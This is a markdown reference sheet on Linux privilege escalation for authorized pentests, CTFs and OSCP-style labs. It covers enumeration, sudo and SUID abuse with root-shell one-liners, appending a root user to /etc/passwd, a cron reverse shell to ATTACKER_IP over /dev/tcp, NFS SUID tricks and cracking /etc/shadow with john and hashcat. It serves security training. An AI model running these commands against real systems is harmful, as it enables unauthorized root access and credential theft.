# 🐧 Linux Privilege Escalation

> A structured reference for enumerating and exploiting common Linux privilege escalation vectors, intended for use in authorized penetration testing, CTFs, and security training labs (e.g., HackTheBox, TryHackMe, OSCP prep).

---

## 📑 Table of Contents

1. [Linux Enumeration](#-linux-enumeration)
2. [Kernel Exploits](#-kernel-exploits)
3. [Sudo Privileges](#-sudo-privileges)
4. [Exploiting Program Features](#-exploiting-program-features)
5. [SUID / SGID](#-suid--sgid)
6. [Linux Capabilities](#-linux-capabilities)
7. [Cron Jobs](#-cron-jobs)
8. [PATH Hijacking](#-path-hijacking)
9. [NFS Privilege Escalation](#-nfs-privilege-escalation)
10. [SSH Keys & Credentials](#-ssh-keys--credentials)
11. [Password Cracking (unshadow + john + hashcat)](#-password-cracking-unshadow--john--hashcat)
12. [References](#-references)

---

## 🔍 Linux Enumeration

Collect system information to identify potential privilege escalation vectors.

### System Information

**Hostname**
```bash
hostname
```
Reveals the target's role on the network.

**Kernel & OS Information**
```bash
uname -a
cat /proc/version
cat /etc/issue
```
Identifies the distribution and kernel version — useful for matching known kernel exploits.

### User Enumeration

**Current User & Groups**
```bash
id
```
Check for privileged group memberships: `sudo`, `docker`, `lxd`, `adm`, `disk`.

**Sudo Privileges**
```bash
sudo -l
```
Lists commands executable with elevated privileges.

**Environment Variables**
```bash
env
```
Inspect `PATH` for potential PATH hijacking opportunities.

### Process Enumeration

**Running Processes**
```bash
ps aux
```
Look for services running as root or processes leaking credentials.

**Command History**
```bash
history
```
Search for passwords, tokens, SSH commands, or sensitive admin operations.

### Automated Enumeration — LinPEAS

```bash
chmod +x linpeas.sh
./linpeas.sh
```

Filter for high-value findings:
```bash
./linpeas.sh | grep -Ei "sudo|SUID|Capabilities|Cron|Writable|Password|SSH|Docker|LXD|Kernel|NFS"
```

**Focus areas:** sudo rights, SUID binaries, capabilities, cron jobs, writable files/dirs, credentials, SSH keys, Docker/LXD, kernel version, NFS shares.

### Useful `find` Commands

| Target | Command |
|---|---|
| SUID files | `find / -perm -u=s -type f 2>/dev/null` |
| Writable directories | `find / -writable -type d 2>/dev/null` |
| Writable files | `find / -writable -type f 2>/dev/null` |
| Capabilities | `getcap -r / 2>/dev/null` |
| Config files | `find / -name "*.conf" 2>/dev/null` |
| Backup files | `find / -name "*.bak" 2>/dev/null` |
| Log files | `find / -name "*.log" 2>/dev/null` |

---

## 💥 Kernel Exploits

**Idea:** exploit a known vulnerability in the running kernel version to escalate to root.

**Methodology**

1. **Identify kernel version**
   ```bash
   uname -a
   ```
2. **Search for matching exploits**
   ```bash
   searchsploit <kernel version>
   ```
   Also check Google, Exploit-DB, and Linux Exploit Suggester.
3. **Run the exploit**
   ```bash
   ./exploit
   ```
   Result: root shell.

> ⚠️ **Notes:** Confirm the exploit precisely matches the kernel/distro before running it — kernel exploits can crash or corrupt the target system. Understand what the exploit does before executing it.

---

## 🔑 Sudo Privileges

**Check sudo permissions**
```bash
sudo -l
```
Identifies binaries the current user can run as root — these may be abusable for privilege escalation.

**GTFOBins** → [https://gtfobins.github.io/](https://gtfobins.github.io/)
Cross-reference allowed sudo binaries against GTFOBins for known escalation techniques.

---

## 🛠 Exploiting Program Features

Some binaries have no direct CVE but expose built-in features (shell-out, file read/write, config loading) that can be abused.

**Common candidates:** `vim`, `find`, `tar`, `zip`, `apache2`

**Idea:** look for options that let the program execute commands, read sensitive files, write files, or load arbitrary configs.

### Examples

**Vim**
```bash
sudo vim -c ':!/bin/sh'
```
→ Root shell.

**Find**
```bash
sudo find . -exec /bin/sh \; -quit
```
→ Root shell.

**Apache2**
```bash
sudo apache2 -f /etc/shadow
```
→ Abuses the `-f` config flag to read a sensitive file.

---

## 🧩 SUID / SGID

**Idea:** a SUID-enabled binary runs with the privileges of its *owner*, not the invoking user. If a root-owned binary has the SUID bit set, it may be abused for privilege escalation.

### Enumeration

```bash
find / -type f -perm -04000 -ls 2>/dev/null
```

Look for:
- Root-owned binaries
- Known exploitable binaries (cross-check with GTFOBins)

Reference: [https://gtfobins.github.io/](https://gtfobins.github.io/)

### Exploitation

If `vim` has the SUID bit set:
```bash
vim -c ':!/bin/sh'
```
→ Root shell.

### Reading `/etc/shadow`

If the file is readable:
```bash
unshadow passwd shadow > hashes.txt
john hashes.txt
```

### Adding a Root User

If `/etc/passwd` is writable, append a UID-0 entry:
```
attacker:$hash:0:0::/root:/bin/bash
```
Then switch to it:
```bash
su attacker
```
→ Root privileges.

---

## 🧬 Linux Capabilities

**Idea:** capabilities grant a binary specific root-like privileges without full root ownership. A misconfigured capability can still lead to full compromise.

### Enumeration

```bash
getcap -r / 2>/dev/null
```

Key capabilities to watch for:
- `cap_setuid`
- `cap_dac_read_search`
- `cap_sys_admin`

### Exploitation

Check the binary against GTFOBins: [https://gtfobins.github.io/](https://gtfobins.github.io/)

Example — Python with `cap_setuid+ep`:
```bash
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```
→ Root shell.

---

## ⏱ Cron Jobs

**Idea:** cron jobs run automatically, often as root. If a root-owned cron job executes a script that is writable by the current user, that script can be modified to run arbitrary code as root.

### Enumeration

```bash
cat /etc/crontab
ls -la /etc/cron*
```

Look for root-owned jobs pointing to writable scripts.

### Exploitation

Example — root executes `/usr/local/bin/backup.sh`:
```bash
ls -la /usr/local/bin/backup.sh
```

If writable, append a reverse shell payload:
```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

Start a listener on the attacker machine:
```bash
nc -lvnp 4444
```
→ Root shell on next cron execution.

### PATH Hijacking via Cron

If a cron job invokes a command without an absolute path (e.g. `backup.sh`), it resolves via `$PATH`. Check:
```bash
echo $PATH
```
If a writable directory appears in `$PATH`, drop a malicious file with the same name there — cron will execute it with root privileges.

---

## 🧭 PATH Hijacking

**Idea:** Linux resolves unqualified command names using the directories listed in `$PATH`. If a privileged script calls a command without specifying its full path, that command can be hijacked.

### Enumeration

```bash
echo $PATH
find / -writable 2>/dev/null
```

### Exploitation

Example — a root script calls `thm` without a full path:
```bash
echo "/bin/bash" > thm
chmod +x thm
export PATH=/tmp:$PATH
```
Then trigger the vulnerable program.
→ Root shell.

---

## 🗂 NFS Privilege Escalation

**Idea:** an NFS export configured with `no_root_squash` allows a remote user to create files on the share that retain root ownership.

### Enumeration

On the target:
```bash
cat /etc/exports
```
Look for the `no_root_squash` option.

### Mounting the Share

From the attacking machine:
```bash
showmount -e TARGET_IP
mount -o rw TARGET_IP:/share /mnt
```

### Exploitation

Build a SUID binary inside the mounted share:
```bash
gcc exploit.c -o shell
chmod +s shell
```

On the target:
```bash
./shell
```
→ Root shell.

---

## 🔐 SSH Keys & Credentials

**Idea:** privilege escalation doesn't always require exploiting a binary — leaked credentials or SSH private keys belonging to a privileged user can grant direct access.

### Enumeration

```bash
find / -name id_rsa 2>/dev/null
grep -Ri "password" /home 2>/dev/null
```

### Exploitation

If a private key is found:
```bash
chmod 600 id_rsa
ssh -i id_rsa user@target
```
→ Access to a higher-privileged account.

---

## 🔓 Password Cracking (unshadow + john + hashcat)

**Idea:** once you've obtained `/etc/passwd` and `/etc/shadow` (via a readable file, backup, SUID abuse, or a full backup archive), you can combine them and attempt to recover plaintext passwords offline.

### 1. Gather the Files

```bash
cat /etc/passwd
cat /etc/shadow
```

Copy both to your attacking machine if needed (via `scp`, a web server, netcat, etc.).

### 2. Combine with `unshadow`

`unshadow` merges `passwd` and `shadow` into a single format John the Ripper can parse:

```bash
unshadow passwd shadow > hashes.txt
```

### 3. Crack with John the Ripper

**Basic run (default wordlist/rules):**
```bash
john hashes.txt
```

**With a specific wordlist (e.g. rockyou.txt):**
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

**Show cracked results:**
```bash
john --show hashes.txt
```

**Resume an interrupted session:**
```bash
john --restore
```

### 4. Alternative: Cracking with Hashcat

If you only have the shadow hash (no need to `unshadow`), identify the hash type first:

```bash
hashcat --example-hashes | grep -A5 -i "sha512crypt"
```

Common shadow hash mode: **1800** (sha512crypt, `$6$`).

```bash
hashcat -m 1800 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
```

Show cracked passwords:
```bash
hashcat -m 1800 hash.txt --show
```

### 5. Identifying Hash Types

If unsure what hash format you're dealing with:

```bash
hashid '$6$examplehash'
```

or

```bash
hash-identifier
```

Common shadow prefixes:

| Prefix | Algorithm |
|---|---|
| `$1$` | MD5 |
| `$2a$` / `$2y$` | Bcrypt |
| `$5$` | SHA-256 |
| `$6$` | SHA-512 |

### 6. Using Cracked Credentials

Once a password is recovered:
```bash
su <username>
```
or, if SSH is exposed:
```bash
ssh <username>@target
```

> 💡 **Tips**
> - Always try the cracked user's password with `sudo -l` — password reuse across accounts is common.
> - Keep a `potfile` (John/Hashcat do this by default) so you never re-crack the same hash twice.
> - If `rockyou.txt` fails, try rule-based attacks (`--rules` in John) or custom wordlists built with `cewl` from target-specific content.

---

## 📚 References

- [GTFOBins](https://gtfobins.github.io/) — curated list of Unix binaries that can be exploited for privilege escalation
- [Exploit-DB](https://www.exploit-db.com/)
- [Linux Exploit Suggester](https://github.com/mzet-/linux-exploit-suggester)
- [LinPEAS (PEASS-ng)](https://github.com/peass-ng/PEASS-ng)

---

> ℹ️ **Disclaimer:** This document is intended strictly for use in authorized security assessments, CTF competitions, and educational lab environments. Never apply these techniques against systems you do not own or have explicit written permission to test.
